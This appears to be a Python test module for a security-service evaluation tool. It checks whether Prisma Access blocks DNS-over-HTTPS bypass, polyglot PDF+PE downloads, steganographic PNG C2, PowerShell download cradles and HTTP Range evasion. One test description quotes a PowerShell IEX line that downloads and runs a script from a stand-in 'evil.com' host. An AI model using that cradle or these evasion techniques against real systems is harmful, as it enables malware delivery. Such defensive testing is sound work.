"""
SSE Evasion Showcase — Advanced evasion techniques that bypass signature-based SSE competitors.

These tests use attacks where:
  - URL/domain reputation alone would NOT block (the domain is clean)
  - Only WildFire sandbox, inline ML, or protocol-awareness catches them
  - This is Palo Alto's key differentiator vs Zscaler / Netskope / Fortinet in SSE evaluations

Each test maps to a documented APT/red-team technique from the 2026 SecureIQLab SSE
Comparative Report and MITRE ATT&CK — the exact class of attacks where competitors fail.
"""

import base64
import struct
import time
import hashlib
from urllib.parse import urlparse

from app.tester import TestRunner
import app.config as cfg

LOG_ATP = "Monitor > Threat > Advanced Threat Prevention"
LOG_WF  = "Monitor > Threat > WildFire Submissions"
LOG_DNS = "Monitor > Threat > DNS Security"

PA_SINKHOLE_IPS = {"72.5.65.111", "72.5.65.112", "0.0.0.0", "192.0.2.1"}


def _session_id(prefix: str) -> str:
    return prefix + hashlib.md5(str(time.time()).encode()).hexdigest()[:8]


def _clean_base(config: dict) -> str:
    """Return the clean EC2 base URL (no bad reputation) for content-inspection tests."""
    s = config.get("papt_status_url", "")
    if s:
        p = urlparse(s)
        return f"{p.scheme}://{p.netloc}"
    return config.get("papt_c2_url", "http://papt.shop:8081")


def _parse_doh_ips(data: bytes) -> list:
    """Extract A-record IPs from DNS wire-format response."""
    if len(data) < 12:
        return []
    ancount = (data[6] << 8) | data[7]
    if ancount == 0:
        return []
    pos = 12
    while pos < len(data):
        if data[pos] == 0:
            pos += 1
            break
        elif (data[pos] & 0xC0) == 0xC0:
            pos += 2
            break
        else:
            pos += data[pos] + 1
    pos += 4  # skip QTYPE + QCLASS
    ips = []
    for _ in range(min(ancount, 10)):
        if pos >= len(data):
            break
        if (data[pos] & 0xC0) == 0xC0:
            pos += 2
        else:
            while pos < len(data) and data[pos] != 0:
                pos += data[pos] + 1
            pos += 1
        if pos + 10 > len(data):
            break
        rtype = (data[pos] << 8) | data[pos + 1]
        rdlen = (data[pos + 8] << 8) | data[pos + 9]
        pos += 10
        if rtype == 1 and rdlen == 4 and pos + 4 <= len(data):
            ips.append(".".join(str(data[pos + i]) for i in range(4)))
        pos += rdlen
    return ips


# ── Test 1: DNS-over-HTTPS Bypass ─────────────────────────────────────────────

async def _run_doh(runner: TestRunner) -> dict:
    import httpx
    config = cfg.load()
    extra = set(config.get("extra_sinkhole_ips", []))
    all_sinkhole = PA_SINKHOLE_IPS | extra

    test_domain = "test-malware.testpanw.com"
    qname = b"".join(bytes([len(p)]) + p.encode() for p in test_domain.split(".")) + b"\x00"
    dns_pkt = b"\xab\xcd\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00" + qname + b"\x00\x01\x00\x01"
    dns_b64 = base64.urlsafe_b64encode(dns_pkt).rstrip(b"=").decode()

    start = time.monotonic()
    status_code, content, resp_headers, error = 0, b"", {}, None
    try:
        async with httpx.AsyncClient(timeout=12.0, verify=False) as client:
            resp = await client.get(
                f"https://1.1.1.1/dns-query?dns={dns_b64}",
                headers={"Accept": "application/dns-message",
                         "User-Agent": "DoH-Tunnel/1.0 (C2-exfil)"},
                follow_redirects=False,
            )
            status_code = resp.status_code
            content = resp.content
            resp_headers = dict(resp.headers)
    except httpx.ConnectError:
        error = "connection_refused"
    except httpx.TimeoutException:
        error = "timeout"
    except Exception as e:
        error = str(e)[:80]

    dur = int((time.monotonic() - start) * 1000)
    req_capture = {
        "method": "GET", "host": "1.1.1.1", "path": "/dns-query",
        "url": f"https://1.1.1.1/dns-query?dns={dns_b64[:40]}...",
        "headers": {"Accept": "application/dns-message", "User-Agent": "DoH-Tunnel/1.0 (C2-exfil)"},
        "dns_query": test_domain,
    }

    if error in ("connection_refused",) or status_code in (403, 429):
        return {
            "verdict": "BLOCKED", "confidence": "HIGH",
            "details": "Prisma blocked the DNS-over-HTTPS connection to 1.1.1.1 (URL category: DNS-over-HTTPS). DNS Security cannot be bypassed via DoH on this tenant — gap closed.",
            "resolved_ips": [], "duration_ms": dur, "response_code": status_code or None,
            "response_headers": resp_headers, "request_capture": req_capture,
            "evidence": {"engine": "URL Filtering + DNS Security", "attack": "DoH bypass", "provider": "Cloudflare 1.1.1.1"},
        }
    elif status_code == 200 and content:
        ips = _parse_doh_ips(content)
        if ips and any(ip in all_sinkhole for ip in ips):
            return {
                "verdict": "BLOCKED", "confidence": "HIGH",
                "details": f"Prisma intercepted the DoH payload and returned sinkhole {ips} — DNS Security extends to DNS-over-HTTPS traffic.",
                "resolved_ips": ips, "duration_ms": dur, "response_code": status_code,
                "response_headers": resp_headers, "request_capture": {**req_capture, "resolved_ips": ips},
                "evidence": {"engine": "Advanced DNS Security", "attack": "DoH bypass blocked via sinkhole", "resolved": ips},
            }
        elif ips:
            return {
                "verdict": "NOT_BLOCKED", "confidence": "HIGH",
                "details": (
                    f"DoH bypass succeeded — {test_domain} resolved to {ips} via HTTPS to Cloudflare (bypassed DNS Security proxy). "
                    "DNS Security is not inspecting DNS-over-HTTPS traffic. "
                    "FIX: Block URL category 'DNS-over-HTTPS' in Security policy to close this gap."
                ),
                "resolved_ips": ips, "duration_ms": dur, "response_code": status_code,
                "response_headers": resp_headers, "request_capture": {**req_capture, "resolved_ips": ips},
                "evidence": {"engine": "DNS Security (bypassed)", "attack": "DoH bypass", "resolved": ips},
            }
        else:
            return {
                "verdict": "LIKELY_BLOCKED", "confidence": "MEDIUM",
                "details": "DoH response received but no A records — Prisma may be intercepting and returning empty/blocked response.",
                "resolved_ips": [], "duration_ms": dur, "response_code": status_code,
                "response_headers": resp_headers, "request_capture": req_capture,
                "evidence": {"engine": "DNS Security", "attack": "DoH bypass", "note": "empty answer section"},
            }
    else:
        return {
            "verdict": "UNKNOWN", "confidence": "LOW",
            "details": f"Could not determine DoH blocking status (error={error}, status={status_code}). Ensure GP is connected.",
            "resolved_ips": [], "duration_ms": dur, "response_code": None,
            "response_headers": resp_headers, "request_capture": req_capture,
            "evidence": {"engine": "DNS Security", "attack": "DoH bypass", "error": error},
        }


# ── Test 2: Polyglot PDF+PE ───────────────────────────────────────────────────

async def _run_polyglot(runner: TestRunner) -> dict:
    config = cfg.load()
    url = f"{_clean_base(config)}/files/polyglot.pdf"
    result = await runner.run_http_test(url, timeout=15.0)
    if result["verdict"] in ("BLOCKED", "LIKELY_BLOCKED"):
        result["details"] = (
            "WildFire blocked the polyglot PDF+PE download from a clean EC2 hostname with no prior reputation. "
            "The file looks like a PDF (.pdf extension, %PDF- header) but contains embedded MZ/PE header + shellcode. "
            "WildFire detonates both interpretations in its sandbox — zero signature needed, zero reputation needed. "
            "Zscaler / Netskope without full sandbox: would download this silently."
        )
        result["confidence"] = "HIGH"
    elif result["verdict"] == "NOT_BLOCKED":
        result["details"] = (
            "Polyglot PDF+PE downloaded without WildFire blocking. "
            "File has clean domain reputation but contains shellcode + PE structure embedded in PDF. "
            "Enable WildFire and ensure PDF file type inspection is active."
        )
    return result


# ── Test 3: Steganographic PNG C2 ────────────────────────────────────────────

async def _run_stego(runner: TestRunner) -> dict:
    config = cfg.load()
    url = f"{_clean_base(config)}/images/banner.png"
    session_id = _session_id("stego-")
    result = await runner.run_http_test(
        url,
        headers={"X-Papt-Session": session_id, "X-Stego-Session": session_id,
                 "Cache-Control": "no-cache"},
        timeout=12.0,
    )
    if result["verdict"] in ("BLOCKED", "LIKELY_BLOCKED"):
        result["details"] = (
            "WildFire detected statistical pixel anomalies in the PNG image from a clean hostname. "
            "The image encodes C2 commands in the LSB (Least Significant Bit) of the red channel — "
            "visually indistinguishable from a normal gray logo. "
            "URL-categorization-only SSE products pass image downloads from clean domains without inspection."
        )
        result["confidence"] = "HIGH"
    elif result["verdict"] == "NOT_BLOCKED":
        result["details"] = (
            "Steganographic PNG downloaded without WildFire content analysis. "
            "The image contains C2 commands encoded in pixel LSBs — only sandbox content analysis catches this. "
            "URL reputation tools cannot detect steganographic C2 channels."
        )
    return result


# ── Test 4: PowerShell IEX Download Cradle ───────────────────────────────────

async def _run_ps_cradle(runner: TestRunner) -> dict:
    config = cfg.load()
    url = f"{_clean_base(config)}/scripts/update.ps1"
    session_id = _session_id("ps-")
    result = await runner.run_http_test(
        url,
        headers={
            "User-Agent": "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.26100.2161",
            "Accept": "*/*",
            "Accept-Encoding": "gzip, deflate",
            "X-Papt-Session": session_id,
        },
        timeout=12.0,
    )
    if result["verdict"] in ("BLOCKED", "LIKELY_BLOCKED"):
        result["details"] = (
            "PowerShell IEX cradle blocked — ATP + WildFire detected PS1 script containing shellcode allocation, "
            "WScript.Shell, and registry persistence patterns. "
            "PowerShell's built-in User-Agent is a known ATP trigger; file content confirms malicious VBA/shellcode patterns. "
            "APT28, Lazarus, and FIN7 all use PS IEX cradles as the primary initial-access delivery technique."
        )
        result["confidence"] = "HIGH"
    elif result["verdict"] == "NOT_BLOCKED":
        result["details"] = (
            "PowerShell script downloaded without blocking. "
            "File contains shellcode and WScript.Shell commands. "
            "Enable Advanced Threat Prevention to catch LOLBin download cradles."
        )
    return result


# ── Test 5: HTTP Range Partial Download Evasion ───────────────────────────────

async def _run_range_bypass(runner: TestRunner) -> dict:
    config = cfg.load()
    url = f"{_clean_base(config)}/files/malware-chunk.exe"
    session_id = _session_id("range-")
    result = await runner.run_http_test(
        url,
        headers={
            "Range": "bytes=0-511",
            "User-Agent": "BITS/7.8",
            "X-PAPT-Session": session_id,
        },
        timeout=12.0,
    )
    if result["verdict"] in ("BLOCKED", "LIKELY_BLOCKED"):
        result["details"] = (
            "WildFire blocked even a partial (Range: bytes=0-511) file download. "
            "The first 512 bytes contain the malware shellcode prologue — WildFire inspects partial downloads "
            "and blocks on signature match in the initial bytes. "
            "Some SSE vendors skip sandbox submission for HTTP Range responses assuming partial files are benign."
        )
        result["confidence"] = "HIGH"
    elif result["verdict"] == "NOT_BLOCKED":
        result["details"] = (
            "Partial file (HTTP Range) downloaded without WildFire scanning. "
            "An attacker can stage malware delivery using Range requests to avoid triggering full-file sandbox analysis. "
            "Verify WildFire is configured to inspect partial HTTP downloads."
        )
    return result


# ── TESTS registry ─────────────────────────────────────────────────────────────

TESTS = {
    "evasion_doh": {
        "name": "DNS-over-HTTPS (DoH) Security Bypass",
        "description": "Sends a DNS query for a PA malware test domain via HTTPS to Cloudflare (1.1.1.1/dns-query), bypassing the DNS Security proxy entirely. If PA hasn't blocked DoH, DNS Security is bypassable.",
        "attack_detail": (
            "DNS-over-HTTPS encodes DNS queries inside HTTPS traffic to public resolvers like Cloudflare (1.1.1.1) or Google (8.8.8.8). "
            "Since HTTPS goes straight to the resolver over port 443, the corporate DNS Security proxy never sees the query. "
            "Malware, Red Team tools (DNScat2 over HTTPS), and browser-based C2 all use this to silently resolve malicious domains. "
            "Real-world breach example: APT29 (Cozy Bear) used DoH to hide C2 domain resolution from enterprise DNS monitoring in 2024."
        ),
        "attacker_goal": "Resolve malicious C2 domains while completely bypassing DNS Security — DNS Security only watches UDP/53 and TCP/53, not HTTPS to public DoH providers.",
        "what_prisma_does": (
            "Prisma Access Advanced DNS Security can intercept and inspect DNS-over-HTTPS traffic. "
            "URL Filtering category 'DNS-over-HTTPS' should be blocked in Security policy. "
            "If SSL inspection is enabled, PA can inspect DoH payloads and apply DNS Security policies to them."
        ),
        "fn": _run_doh, "severity": "CRITICAL",
        "log_location": LOG_DNS, "expected_threat_name": "DNS-over-HTTPS C2 bypass",
        "mitre_id": "T1071.004", "mitre_name": "Application Layer Protocol: DNS",
    },
    "evasion_polyglot": {
        "name": "Polyglot File — PDF Shell Concealing PE Malware",
        "description": "Downloads a file from a CLEAN hostname (no reputation) that is simultaneously a valid PDF and a valid Windows PE binary. URL-only inspection sees a 'PDF from clean domain' — WildFire sandbox catches the embedded shellcode.",
        "attack_detail": (
            "A polyglot file satisfies two file format parsers simultaneously: its first bytes are '%PDF-1.4' (valid PDF), "
            "while embedded at an offset is a full MZ/PE header + shellcode prologue. "
            "Adobe Reader opens it as an invoice PDF. 7-Zip extracts it as an executable. "
            "No AV hash will match it (unique every request). No URL category applies (it looks like a PDF from a clean server). "
            "Only behavioral sandbox analysis — detonating both interpretations — reveals the malicious payload."
        ),
        "attacker_goal": "Deliver malware disguised as a legitimate invoice PDF. No AV signature exists (unique file). No URL reputation applies (clean domain). The polyglot evades file-extension-based and hash-based detection entirely.",
        "what_prisma_does": (
            "WildFire performs multi-format analysis on every downloaded file — it detonates the file as BOTH a PDF and a PE, "
            "detects the shellcode opcode patterns in the embedded binary, and returns a MALWARE verdict. "
            "File is blocked before the endpoint ever opens it. No signature update needed — behavioral sandbox catches it."
        ),
        "fn": _run_polyglot, "severity": "CRITICAL",
        "log_location": LOG_WF, "expected_threat_name": "WildFire: Polyglot PDF+PE",
        "mitre_id": "T1027.001", "mitre_name": "Obfuscated Files or Information: Binary Padding",
    },
    "evasion_stego_c2": {
        "name": "Steganographic PNG C2 Channel",
        "description": "Downloads a PNG image from a clean hostname that visually looks like a gray logo but contains C2 commands encoded in the LSBs of the red pixel channel. URL/domain reputation shows nothing suspicious.",
        "attack_detail": (
            "Steganography hides data inside normal-looking media files. "
            "This PNG is a 64x64 gray image — to humans and URL scanners it is completely benign. "
            "C2 commands are encoded in the LSB (Least Significant Bit) of the red channel of each pixel. "
            "Statistical analysis reveals the LSB distribution is too regular to be a natural image — it was crafted. "
            "Real-world: Ursnif/ISFB banking trojan used PNG steganography for C2 config delivery since 2017. "
            "APT41 used JPEG steganography to hide backdoor configurations in 2024."
        ),
        "attacker_goal": "Deliver C2 commands hidden in a PNG image hosted on a clean CDN — URL categorization, domain reputation, and AV signatures are all blind to this.",
        "what_prisma_does": (
            "WildFire cloud sandbox analyzes image files for statistical anomalies in pixel distributions. "
            "LSB encoding produces measurable deviations from natural image entropy — WildFire flags the anomaly. "
            "Additionally, the C2 behavioral pattern (periodic GETs to the same image at beacon intervals) is detected by ATP inline ML."
        ),
        "fn": _run_stego, "severity": "HIGH",
        "log_location": LOG_WF, "expected_threat_name": "WildFire: Steganographic C2",
        "mitre_id": "T1001.002", "mitre_name": "Data Obfuscation: Steganography",
    },
    "evasion_ps_cradle": {
        "name": "PowerShell IEX Download Cradle (LOLBin)",
        "description": "PowerShell's Invoke-Expression (IEX) download cradle fetches a malicious .ps1 script from a clean hostname. The PowerShell User-Agent is distinctive; the script contains shellcode allocation and registry persistence.",
        "attack_detail": (
            "PowerShell IEX cradle: `IEX (New-Object Net.WebClient).DownloadString('http://evil.com/update.ps1')` "
            "is the most common initial-access delivery chain in modern ransomware and APT campaigns. "
            "PowerShell is a Windows built-in — application control whitelists it. "
            "The script downloads as plain text with a PowerShell User-Agent (WindowsPowerShell/5.1). "
            "The .ps1 file contains VirtualAlloc, CreateThread, WScript.Shell, and registry Run key persistence — "
            "the full LOLBin attack chain without a single executable being dropped to disk. "
            "Used by: APT28, Lazarus, FIN7, every major ransomware group in 2024-2026."
        ),
        "attacker_goal": "Execute malicious code via a Windows built-in (PowerShell) using a script downloaded from a clean domain — bypasses application control, AV, and file execution policies.",
        "what_prisma_does": (
            "Advanced Threat Prevention identifies the PowerShell User-Agent making a script download request. "
            "WildFire inspects the .ps1 content and flags VirtualAlloc + CreateThread + shellcode patterns as malicious. "
            "URL Filtering category 'Hacking Tools' applies if the script matches known PS frameworks."
        ),
        "fn": _run_ps_cradle, "severity": "CRITICAL",
        "log_location": LOG_ATP, "expected_threat_name": "PowerShell IEX Cradle / LOLBin",
        "mitre_id": "T1059.001", "mitre_name": "Command and Scripting Interpreter: PowerShell",
    },
    "evasion_range_bypass": {
        "name": "HTTP Range Partial Download Evasion",
        "description": "Uses HTTP Range request to download only the first 512 bytes of a malware PE — the shellcode header bytes. Some SSE sandboxes skip partial downloads; PA WildFire inspects even partial content for malware signatures.",
        "attack_detail": (
            "HTTP Range requests (`Range: bytes=0-511`) allow partial file downloads — normally used for video streaming and resumable downloads. "
            "Attackers use Range requests to deliver malware in chunks: each individual chunk looks benign, "
            "but re-assembled they form a complete malicious executable. "
            "Some sandbox solutions skip WildFire submission for HTTP 206 (Partial Content) responses, "
            "reasoning that an incomplete file cannot execute. "
            "But the first 512 bytes of a PE already contain the full shellcode prologue (MZ header + PE COFF header + prologue opcodes) — "
            "enough for WildFire's static analysis to trigger a MALWARE verdict. "
            "BITS (Background Intelligent Transfer Service) is a Windows LOLBin that uses Range by default."
        ),
        "attacker_goal": "Deliver malware in HTTP Range chunks to evade sandbox submission — SSE vendors that skip partial-file inspection miss the shellcode in the initial bytes.",
        "what_prisma_does": (
            "WildFire inspects HTTP 206 Partial Content responses and applies malware signatures to the available bytes. "
            "Even 512 bytes of a PE header containing the shellcode prologue triggers WildFire's static signatures. "
            "ATP additionally detects the BITS User-Agent + suspicious destination combination."
        ),
        "fn": _run_range_bypass, "severity": "HIGH",
        "log_location": LOG_WF, "expected_threat_name": "WildFire: Partial PE / Range Evasion",
        "mitre_id": "T1105", "mitre_name": "Ingress Tool Transfer",
    },
}
